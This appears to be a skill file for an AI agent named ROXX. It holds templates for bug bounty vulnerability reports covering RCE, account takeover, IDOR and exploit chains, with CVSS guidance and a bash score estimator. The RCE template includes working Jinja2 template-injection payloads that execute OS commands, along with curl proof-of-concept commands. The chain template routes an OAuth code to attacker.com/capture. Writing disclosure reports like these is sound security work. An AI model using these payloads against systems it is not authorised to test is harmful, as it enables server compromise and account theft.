---
name: report-writer
description: >-
  Generates professional H1/Bugcrowd/Intigriti vulnerability reports with 
  CVSS scoring, impact analysis, PoC formatting, and chain documentation.
  Activate when ROXX needs to write or format a bug report.
---

# REPORT WRITER — PROFESSIONAL BUG REPORT FORGE v15.0

## CVSS 3.1 QUICK REFERENCE

| Metric | Critical | High |
|--------|----------|------|
| AV (Attack Vector) | N (Network) | N |
| AC (Complexity) | L (Low) | L |
| PR (Privileges Required) | N (None) | L (Low) |
| UI (User Interaction) | N (None) | N |
| S (Scope) | C (Changed) | U |
| C (Confidentiality) | H | H |
| I (Integrity) | H | H |
| A (Availability) | H | H |

**P1 Critical template:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` → **10.0**
**P2 High template:**    `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` → **8.1**

---

## REPORT TEMPLATE — RCE

```markdown
# [Critical] Remote Code Execution via [VECTOR] in [ENDPOINT]

## Summary

An unauthenticated attacker can execute arbitrary OS commands on the 
[TARGET] server by exploiting [VULN_TYPE] in the `[ENDPOINT]` endpoint. 
This results in full server compromise, credential extraction, and 
lateral movement into internal infrastructure.

## Severity Rating

**Critical — CVSS 3.1: 9.8**
`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

## Vulnerability Details

- **Type:** Remote Code Execution (RCE) — [SSTI/CMDi/Deserial/FileUpload]
- **Endpoint:** `POST /api/endpoint`
- **Parameter:** `template` / `cmd` / `file`
- **Authentication Required:** No

## Steps to Reproduce

1. Send the following request to `https://target.com/api/endpoint`:

\`\`\`http
POST /api/endpoint HTTP/1.1
Host: target.com
Content-Type: application/json

{"template": "{{7*7}}", "name": "test"}
\`\`\`

2. Observe the response contains `49` — confirming SSTI:

\`\`\`json
{"result": "Hello 49"}
\`\`\`

3. Escalate to RCE:

\`\`\`http
POST /api/endpoint HTTP/1.1
Host: target.com
Content-Type: application/json

{"template": "{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0].strip().decode()}}"}
\`\`\`

4. Response contains OS command output:

\`\`\`
uid=1000(app) gid=1000(app) groups=1000(app)
\`\`\`

## Proof of Concept

\`\`\`bash
curl -sk -X POST "https://target.com/api/endpoint" \
  -H "Content-Type: application/json" \
  -d '{"template":"{{7*7}}"}'
# Response: {"result":"Hello 49"}

# RCE
curl -sk -X POST "https://target.com/api/endpoint" \
  -H "Content-Type: application/json" \
  -d '{"template":"{{request.application.__globals__.__builtins__.__import__(\"os\").popen(\"id\").read()}}"}'
\`\`\`

## Impact

An attacker can:
- Execute arbitrary OS commands as the application user
- Extract database credentials, API keys, and secrets from the environment
- Establish persistent reverse shell access
- Pivot to internal network / cloud metadata service
- Access all customer data stored on the server

**Business impact:** Complete server compromise, potential data breach 
affecting all [N] users, regulatory exposure (GDPR/CCPA).

## Remediation

1. **Disable user-controlled template rendering.** Use static templates only.
2. If templating is required, use sandboxed engines (Jinja2 sandbox mode).
3. Implement strict input validation — reject `{`, `}`, `__`, `class`.
4. Run the application in a minimal container with no shell access.
5. Apply principle of least privilege to the application user.
```

---

## REPORT TEMPLATE — ACCOUNT TAKEOVER

```markdown
# [Critical] Account Takeover via [OAuth Misconfiguration / Password Reset / JWT Bypass]

## Summary

An attacker can take over any user account on [TARGET] by exploiting 
[VULN_TYPE]. No interaction from the victim is required beyond [condition].

## Severity

**Critical — CVSS 3.1: 9.1**
`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N`

## Steps to Reproduce

1. **[Step 1]**
2. **[Step 2]**
3. **[Step 3 — result: authenticated as victim]**

## Proof of Concept

\`\`\`bash
# Step 1 — [action]
curl -sk "[URL]" [params]

# Step 2 — [action]  
curl -sk "[URL]" [params]

# Confirm ATO
curl -sk "https://target.com/api/me" \
  -H "Authorization: Bearer OBTAINED_TOKEN"
# Returns victim's account data
\`\`\`

## Impact

- Full access to victim account (messages, payment methods, PII)
- Mass ATO possible by automating for all registered user IDs
- Estimated affected users: [N]

## Remediation

[Specific fix]
```

---

## REPORT TEMPLATE — IDOR / MASS DATA EXPOSURE

```markdown
# [High] Insecure Direct Object Reference — Unauthorized Access to [RESOURCE]

## Summary

An authenticated user can access or modify any other user's [RESOURCE] 
by changing the `id` parameter in the API request. This exposes 
[PII/financial data/private content] for all [N] registered users.

## Severity

**High — CVSS 3.1: 8.1**
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`

## Steps to Reproduce

1. Register two accounts: `attacker@evil.com` and `victim@example.com`
2. As attacker, retrieve your own resource:
   ```
   GET /api/v1/users/ATTACKER_ID/documents HTTP/1.1
   Authorization: Bearer ATTACKER_TOKEN
   ```
3. Change `ATTACKER_ID` to `VICTIM_ID`:
   ```
   GET /api/v1/users/VICTIM_ID/documents HTTP/1.1
   Authorization: Bearer ATTACKER_TOKEN
   ```
4. Response returns victim's private documents — **no authorization error**.

## Impact

- Exposure of all users' [data type]
- Mass extraction possible via sequential ID sweep (1 → N)
- Estimated records exposed: [N]
- Data includes: [list PII fields]

## Remediation

1. Implement server-side authorization: verify `request.user.id == resource.owner_id`
2. Never trust client-supplied IDs for authorization decisions
3. Use UUIDs instead of sequential integers (defense in depth)
```

---

## CHAIN REPORT TEMPLATE

```markdown
# [Critical] Exploit Chain: [P3 + P3 = P1] — [SHORT DESCRIPTION]

## Summary

By chaining two lower-severity vulnerabilities, a full [account takeover / 
RCE / data breach] is achievable without any victim interaction.

## Chain Overview

```
[Vuln A: Open Redirect in /redirect]
         +
[Vuln B: OAuth missing state param in /oauth/authorize]
         =
[P1: Full account takeover of any user]
```

## Individual Vulnerabilities

### Vulnerability A — Open Redirect (P3)
- **Endpoint:** `GET /redirect?url=`
- **PoC:** `https://target.com/redirect?url=https://attacker.com`
- **Severity standalone:** Low

### Vulnerability B — OAuth Missing State (P3)
- **Endpoint:** `GET /oauth/authorize`
- **Issue:** No `state` parameter validation → CSRF possible
- **Severity standalone:** Medium

## Chain Execution

1. Attacker crafts OAuth flow pointing redirect_uri to the open redirect:
   ```
   https://target.com/oauth/authorize
     ?client_id=app
     &redirect_uri=https://target.com/redirect?url=https://attacker.com/capture
     &response_type=code
     &scope=openid
   ```
2. Victim clicks attacker's link (or attacker uses CSRF)
3. OAuth code is sent to `attacker.com/capture`
4. Attacker exchanges code for access token
5. **Full ATO achieved**

## Combined Impact

**Critical.** Full account takeover for any user. No prior authentication 
required. Victim interaction: single click (or zero with CSRF).

## Remediation

1. Validate `redirect_uri` against an exact allowlist
2. Implement and validate `state` parameter (CSRF protection)
```

---

## CVSS CALCULATOR (bash)

```bash
#!/usr/bin/env bash
# Quick CVSS 3.1 base score estimator
cvss_estimate() {
  local desc="$1"
  echo "Analyzing: $desc"
  
  # RCE / code execution
  echo "$desc" | grep -qi "rce\|code execution\|command inject" \
    && echo "CVSS: 9.8 | Critical | CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H" && return
  
  # Auth bypass / ATO
  echo "$desc" | grep -qi "account takeover\|auth bypass\|privilege esc" \
    && echo "CVSS: 9.1 | Critical | CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N" && return
  
  # SSRF → cloud creds
  echo "$desc" | grep -qi "ssrf.*cloud\|metadata\|imds" \
    && echo "CVSS: 9.0 | Critical | CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N" && return
  
  # SQLi
  echo "$desc" | grep -qi "sql inject\|sqli" \
    && echo "CVSS: 8.8 | High | CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H" && return
  
  # IDOR / mass data
  echo "$desc" | grep -qi "idor\|mass.*exposure\|unauthorized access" \
    && echo "CVSS: 8.1 | High | CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N" && return
  
  # XSS stored
  echo "$desc" | grep -qi "stored xss\|persistent xss" \
    && echo "CVSS: 6.1 | Medium | CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N" && return
  
  echo "CVSS: Manual review needed"
}

cvss_estimate "$1"
```
